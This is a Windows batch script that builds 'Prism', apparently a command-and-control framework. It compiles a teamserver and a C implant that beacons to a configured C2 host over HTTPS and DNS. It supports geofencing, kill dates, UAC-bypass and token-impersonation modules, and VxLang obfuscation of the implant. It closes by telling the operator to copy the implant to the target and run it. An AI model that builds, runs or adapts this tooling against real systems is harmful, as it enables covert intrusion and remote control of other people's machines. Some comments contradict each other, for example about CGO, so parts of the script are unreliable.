@echo off
REM ====================================================================
REM  Prism build (Windows / MSVC) - end-to-end.
REM
REM  Run from any directory.  Prereqs:
REM    * Go 1.22+ on PATH
REM    * MSVC Build Tools with vcvars64.bat (default install path
REM      auto-detected; pass -Vcvars to override)
REM    * (Optional) w64devkit or any MinGW gcc if you want to cross-
REM      build with --toolchain mingw
REM    * (Optional) VxLang 2.3+ in -VxLang dir for post-build
REM      protection - skip with -SkipVxLang
REM
REM  Production build (default):
REM    build.bat -C2Host c2.example.com -CDomain c2.example.com
REM
REM  Localhost test build:
REM    build.bat -Localhost
REM      -> auto-fills host=127.0.0.1, domain=c2.local, port=8443
REM      -> skips geofence + kill date
REM      -> prints exact run commands at the end
REM
REM  Other options:
REM    build.bat -Toolchain mingw -Compiler x86_64-w64-mingw32-gcc
REM    build.bat -SkipVxLang
REM    build.bat -BuildModules uac_cmstplua,token_impersonate
REM ====================================================================

setlocal EnableDelayedExpansion

REM ---------- argument parsing ---------------------------------------
set "C2HOST="
set "C2DOMAIN="
set "C2PORT="
set "TOOLCHAIN="
set "COMPILER="
set "VCVARS="
set "GCC_BIN="
set "BUILD_MODULES="
set "PRISM_DIR=%~dp0"
set "VXLANG_DIR="
set "SKIP_VXLANG=0"
set "LOCALHOST=0"
set "GEO_LOCALE="
set "GEO_TZ="
set "KILL_DATE="

:parse_args
if "%~1"=="" goto :args_done
if /i "%~1"=="-C2Host"      ( set "C2HOST=%~2"     & shift & shift & goto :parse_args )
if /i "%~1"=="-CDomain"     ( set "C2DOMAIN=%~2"   & shift & shift & goto :parse_args )
if /i "%~1"=="-C2Port"      ( set "C2PORT=%~2"     & shift & shift & goto :parse_args )
if /i "%~1"=="-Toolchain"   ( set "TOOLCHAIN=%~2"  & shift & shift & goto :parse_args )
if /i "%~1"=="-Compiler"    ( set "COMPILER=%~2"   & shift & shift & goto :parse_args )
if /i "%~1"=="-Vcvars"      ( set "VCVARS=%~2"     & shift & shift & goto :parse_args )
if /i "%~1"=="-Gcc"         ( set "GCC_BIN=%~2"   & shift & shift & goto :parse_args )
if /i "%~1"=="-BuildModules" ( set "BUILD_MODULES=%~2" & shift & shift & goto :parse_args )
if /i "%~1"=="-VxLang"      ( set "VXLANG_DIR=%~2" & shift & shift & goto :parse_args )
if /i "%~1"=="-SkipVxLang"  ( set "SKIP_VXLANG=1"  & shift & goto :parse_args )
if /i "%~1"=="-PrismDir"    ( set "PRISM_DIR=%~2"  & shift & shift & goto :parse_args )
if /i "%~1"=="-Localhost"   ( set "LOCALHOST=1"     & shift & goto :parse_args )
if /i "%~1"=="-GeoLocale"   ( set "GEO_LOCALE=%~2" & shift & shift & goto :parse_args )
if /i "%~1"=="-GeoTimezone" ( set "GEO_TZ=%~2"     & shift & shift & goto :parse_args )
if /i "%~1"=="-KillDate"    ( set "KILL_DATE=%~2"  & shift & shift & goto :parse_args )
echo Unknown arg: %~1
exit /b 1
:args_done

REM ---------- -Localhost: apply localhost-friendly defaults ---------
if "%LOCALHOST%"=="1" (
    if "%C2HOST%"==""   set "C2HOST=127.0.0.1"
    if "%C2DOMAIN%"=="" set "C2DOMAIN=c2.local"
    if "%C2PORT%"==""   set "C2PORT=8443"
    if "%KILL_DATE%"=="" set "KILL_DATE="
    if "%GEO_LOCALE%"=="" set "GEO_LOCALE="
    if "%GEO_TZ%"==""     set "GEO_TZ="
    echo === -Localhost: using host=127.0.0.1 domain=c2.local port=8443 ^(no geo, no kill^)
)

if "%C2HOST%"=="" (
    echo Enter C2 HTTPS host ^(e.g. c2.example.com^):
    set /p C2HOST=
)
if "%C2DOMAIN%"=="" (
    echo Enter C2 DNS domain ^(e.g. c2.example.com^):
    set /p C2DOMAIN=
)

REM ---------- 1. Generate a self-signed TLS cert + leaf SHA-256 pin ----
REM Work dir lives under the prism repo (not %TEMP%) so VxLang's relative
REM paths and any other tooling that touches the output can find it.
set "PRISM_WORK=%PRISM_DIR%.build\%RANDOM%"
mkdir "!PRISM_WORK!" 2>nul
echo === [1/4] Generating self-signed TLS cert ===
REM Run prism-tlsgen from the teamserver dir (where go.mod lives),
REM then copy the cert into the work dir for the build step to use.
pushd "%PRISM_DIR%teamserver"
go run .\cmd\prism-tlsgen -cn !C2HOST! -out "!PRISM_WORK!\tls"
set "RC=!errorlevel!"
popd
if not "!RC!"=="0" (
    echo Failed to generate cert
    exit /b 1
)
set "CERT=tls\server.crt"

REM ---------- 2. Build the Go binaries (builder, server, evm) -----------
REM The teamserver pulls in mattn/go-sqlite3 which is a cgo package; without
REM CGO_ENABLED=1 the driver is a stub and prism-server fails with
REM "Binary was compiled with 'CGO_ENABLED=0', go-sqlite3 requires cgo to
REM work. This is a stub." Default to w64devkit (already on the Desktop
REM in this image). Override with -Gcc <path>.
set "GCC_BIN=C:\Users\user\Desktop\w64devkit\bin\gcc.exe"
set "GCC_PATH_AVAILABLE=0"
if exist "%GCC_BIN%" set "GCC_PATH_AVAILABLE=1"
REM teamserver uses modernc.org/sqlite (pure Go) — no CGO needed.
REM CGO_ENABLED stays 0 throughout.

echo === [2/4] Building Go binaries ===
pushd "%PRISM_DIR%teamserver"
go build -o "!PRISM_WORK!\prism-server.exe"  -ldflags="-s -w"  .\cmd\prism-server
if errorlevel 1 ( popd & echo teamserver build failed & exit /b 1 )
go build -o "!PRISM_WORK!\prism-evm.exe"      -ldflags="-s -w"  .\cmd\prism-evm
go build -o "!PRISM_WORK!\prism-tlsgen.exe"   -ldflags="-s -w"  .\cmd\prism-tlsgen
popd

pushd "%PRISM_DIR%builder"
go build -o "!PRISM_WORK!\prism-build.exe"   .
if errorlevel 1 ( popd & echo builder build failed & exit /b 1 )
popd

REM ---------- 3. Build the C implant (via the Go builder) -------------
echo === [3/4] Building implant ===
set "IMPLANT_DIR=%PRISM_DIR%implant"
set "MODULES_DIR=%PRISM_DIR%modules"
set "OUT_EXE=!PRISM_WORK!\implant.exe"

set "BUILDER_ARGS=--host !C2HOST! --dns-domain !C2DOMAIN! --tls-cert !PRISM_WORK!\!CERT! --implant-dir !IMPLANT_DIR! --modules-dir !MODULES_DIR! --out !OUT_EXE!"
if not "%C2PORT%"==""   set "BUILDER_ARGS=!BUILDER_ARGS! --port !C2PORT!"
if not "%KILL_DATE%"=="" set "BUILDER_ARGS=!BUILDER_ARGS! --kill-date !KILL_DATE!"
if not "%GEO_LOCALE%"=="" set "BUILDER_ARGS=!BUILDER_ARGS! --geo-locale !GEO_LOCALE!"
if not "%GEO_TZ%"==""     set "BUILDER_ARGS=!BUILDER_ARGS! --geo-timezone !GEO_TZ!"

if not "%TOOLCHAIN%"=="" set "BUILDER_ARGS=!BUILDER_ARGS! --toolchain !TOOLCHAIN!"
if not "%COMPILER%"==""  set "BUILDER_ARGS=!BUILDER_ARGS! --compiler !COMPILER!"
if not "%VCVARS%"==""    set "BUILDER_ARGS=!BUILDER_ARGS! --vcvars !VCVARS!"

if not "%BUILD_MODULES%"=="" (
    set "BUILDER_ARGS=!BUILDER_ARGS! --build-modules !BUILD_MODULES! --module-out-dir !PRISM_WORK!\modules"
) else (
    set "BUILDER_ARGS=!BUILDER_ARGS! --build-modules all --module-out-dir !PRISM_WORK!\modules"
)

REM We need the PSK the builder is about to generate, but the builder
REM doesn't expose a flag to print it to stdout in a parseable form.
REM Run it once with --help first to learn the flag, OR just grep the
REM post-build implant.exe for the CFG_PSK byte array. Simpler: ask
REM the builder to dump the PSK to a file, then read it.
set "PSK_FILE=!PRISM_WORK!\.psk.hex"
set "BUILDER_ARGS=!BUILDER_ARGS! --print-psk !PSK_FILE!"
if not exist "!PSK_FILE!" type nul > "!PSK_FILE!"

"!PRISM_WORK!\prism-build.exe" !BUILDER_ARGS!
if errorlevel 1 ( echo Implant build failed & exit /b 1 )

REM Read the PSK the builder wrote (or fall back to the human-readable
REM banner in the build log if the file is empty/missing).
set "PSKHEX="
if exist "!PSK_FILE!" (
    for /f "usebackq delims=" %%P in ("!PSK_FILE!") do (
        if not defined PSKHEX set "PSKHEX=%%P"
    )
)

REM ---------- 4. (Optional) Apply VxLang protection ---------------------
if "%SKIP_VXLANG%"=="1" goto :skip_vxlang
if "%VXLANG_DIR%"=="" (
    if exist "C:\Users\user\Desktop\vxlang.2.3.8.1.full\vxlang.exe" (
        set "VXLANG_DIR=C:\Users\user\Desktop\vxlang.2.3.8.1.full"
    ) else (
        echo VxLang not found; skipping protection.
        goto :skip_vxlang
    )
)

REM vxlang.exe expects the license file named "vxlang.vxm" in its own
REM directory. If it's not there yet, copy the one from the desktop over.
if not exist "%VXLANG_DIR%\vxlang.vxm" (
    if exist "C:\Users\user\Desktop\vxlang(3).vxm" (
        copy /y "C:\Users\user\Desktop\vxlang(3).vxm" "%VXLANG_DIR%\vxlang.vxm" >nul
    ) else (
        echo No .vxm license found; skipping VxLang.
        goto :skip_vxlang
    )
)

echo === [4/4] Applying VxLang protection ===
copy /y "%IMPLANT_DIR%\vxlang.json" "!PRISM_WORK!\vxlang.base.json" >nul
REM vxlang.json stores paths as "../implant.exe" / "../implant.protected.exe"
REM relative to the prism repo root. The build script runs vxlang
REM from the work dir with the binary renamed to "implant.exe", so
REM rewrite the JSON to use bare filenames. We replace just the
REM filename portion ("/../implant.exe" -> "/implant.exe" etc.) so
REM formatting differences (spacing, single/double quotes) don't
REM matter.
(
    for /f "usebackq delims=" %%L in ("!PRISM_WORK!\vxlang.base.json") do (
        set "LINE=%%L"
        setlocal EnableDelayedExpansion
        set "LINE=!LINE:../implant.protected.exe=implant.protected.exe!"
        set "LINE=!LINE:../implant.exe=implant.exe!"
        echo(!LINE!
        endlocal
    )
) > "!PRISM_WORK!\vxlang.json"
del /q "!PRISM_WORK!\vxlang.base.json" 2>nul
copy /y "!OUT_EXE!" "!PRISM_WORK!\implant.exe" >nul
pushd "!PRISM_WORK!"
"%VXLANG_DIR%\vxlang.exe" vxlang.json
set "RC=!errorlevel!"
popd
if not "!RC!"=="0" (
    echo VxLang protection failed ^(check license/paths^).
    goto :skip_vxlang
)
if exist "!PRISM_WORK!\implant.protected.exe" (
    move /y "!PRISM_WORK!\implant.protected.exe" "!PRISM_WORK!\implant.vxlang.exe" >nul
    set "OUT_EXE=!PRISM_WORK!\implant.vxlang.exe"
) else (
    echo VxLang produced no output. Check temp.json in %TEMP%.
)

:skip_vxlang

REM ---------- Extract the PSK the builder just embedded --------------
REM The builder prints "PSK: <hex>" near the end. Re-run it briefly with
REM --help is the cheap way to get nothing useful, so we just grep the
REM builder's own banner. Easier: re-grep the implant.exe for the cert
REM pin (which we already have) and rely on the user to read the PSK
REM from the build output above. Print the run commands instead.

echo.
echo ============================================================
echo   Build complete
echo ============================================================
echo   Implant:  !OUT_EXE!
echo   Cert:     !PRISM_WORK!\!CERT!
echo   Workdir:  !PRISM_WORK!
echo.
echo   PSK is in the builder output above ^(look for "PSK: ").
echo.

if "%LOCALHOST%"=="1" (
    REM Single TLS listener serves both the operator UI and the implant's
    REM encrypted /api/v1/* beacons (merged in api.Server). --https is
    REM accepted for backward compat but ignored. --dns 53530 sidesteps
    :: the Windows mDNS reservation on 5353.
    set "SERVER_API=127.0.0.1:!C2PORT!"
    set "SERVER_DNS=127.0.0.1:53530"
    echo   ----- Localhost test - run these in two terminals -----
    echo.
    echo   Terminal 1 ^(teamserver^):
    echo     "!PRISM_WORK!\prism-server.exe" --api !SERVER_API! --dns !SERVER_DNS! --domain !C2DOMAIN! --psk !PSKHEX! --cert !PRISM_WORK!\tls\server.crt --key !PRISM_WORK!\tls\server.key
    echo.
    echo   Terminal 2 ^(implant^):
    echo     "!OUT_EXE!"
    echo.
    echo   Open the operator UI at:
    echo     https://127.0.0.1:!C2PORT!/   ^(UI + implant beacons on the same port^)
    echo   login: operator / prism   (auto-created only if no operators exist)
    echo.
    echo   First-time setup - add an operator if the default isn't there:
    echo     "!PRISM_WORK!\prism-server.exe" --add-operator operator:testpass123
    echo.
    echo   The implant should beacon in within !C2PORT! default sleep ^(+jitter^).
) else (
    echo   Run the teamserver with:
    echo     "!PRISM_WORK!\prism-server.exe" --api :8443 --dns :53530 --domain !C2DOMAIN! --psk !PSKHEX! --cert !PRISM_WORK!\tls\server.crt --key !PRISM_WORK!\tls\server.key
    echo.
    echo   Then copy !OUT_EXE! to the target and run it.
)
endlocal


